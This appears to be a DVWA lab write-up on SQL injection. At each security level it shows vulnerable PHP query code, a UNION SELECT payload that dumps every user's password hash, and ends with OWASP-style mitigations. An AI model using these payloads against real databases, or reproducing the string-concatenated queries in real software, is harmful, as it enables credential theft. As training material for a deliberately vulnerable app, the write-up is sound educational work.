# DVWA - SQL Injection

## Description

**Vulnerability:** SQL Injection
**Impact:** User-supplied input is concatenated straight into a SQL query, letting an attacker read arbitrary data from the database — including every user's password hash.

Full vulnerable source for each level is in [`./source/`](./source/).

---

## LOW Security Level

The `id` parameter is placed directly inside the query, wrapped in single quotes, with no sanitisation ([`source/low.php`](./source/low.php)):

```php
$id = $_REQUEST[ 'id' ];
$query = "SELECT first_name, last_name FROM users WHERE user_id = '$id';";
```

Because the input is inside `'...'`, we break out of the string and append a `UNION SELECT` to pull the credentials table. The original query returns two columns (`first_name`, `last_name`), so our `UNION` must also return two columns:

```
' UNION SELECT user, password FROM users -- -
```

Result — the usernames and MD5 password hashes of every account are dumped:

![UNION-based dump of all user password hashes](./screenshots/low.png)

The recovered hashes are standard MD5 (e.g. `5f4dcc3b5aa765d61d8327deb882cf99` = `password`) and crack instantly.

---

## MEDIUM Security Level

The input is now passed through `mysqli_real_escape_string()` **and** the form uses a `<select>` drop-down, so the UI never lets you type quotes ([`source/medium.php`](./source/medium.php)):

```php
$id = mysqli_real_escape_string($GLOBALS["___mysqli_ston"], $id);
$query = "SELECT first_name, last_name FROM users WHERE user_id = $id;";
```

The fatal mistake: `$id` is no longer wrapped in quotes, so escaping quotes is irrelevant — the injection is **numeric**. Intercepting the POST request (Burp, or editing the DOM) and sending a raw value bypasses the drop-down entirely:

```
1 UNION SELECT user, password FROM users
```

Result:

![Numeric UNION injection against the POST parameter](./screenshots/medium.png)

---

## HIGH Security Level

The `id` is taken from a **session variable** set on a separate page (`session-input.php`), so it never appears in the request that renders results — an attempt to make blind tooling harder ([`source/high.php`](./source/high.php)):

```php
$id = $_SESSION[ 'id' ];
$query = "SELECT first_name, last_name FROM users WHERE user_id = '$id' LIMIT 1;";
```

The value is still concatenated unsanitised, so it is just as injectable. The `LIMIT 1` is neutralised by commenting out the rest of the query. Submit the payload on the session-input page:

```
' UNION SELECT user, password FROM users -- -
```

Result:

![Session-based high-level UNION injection](./screenshots/high.png)

---

## Mitigation

- Use **parameterised queries / prepared statements** (`mysqli`/PDO bound parameters) — never string concatenation.
- Apply least-privilege DB accounts and disallow stacked/`UNION` where not needed.
- Store passwords with a slow salted hash (bcrypt/argon2), never MD5.

## Resources

- https://owasp.org/www-community/attacks/SQL_Injection
- https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html
- https://portswigger.net/web-security/sql-injection
- https://bobby-tables.com/
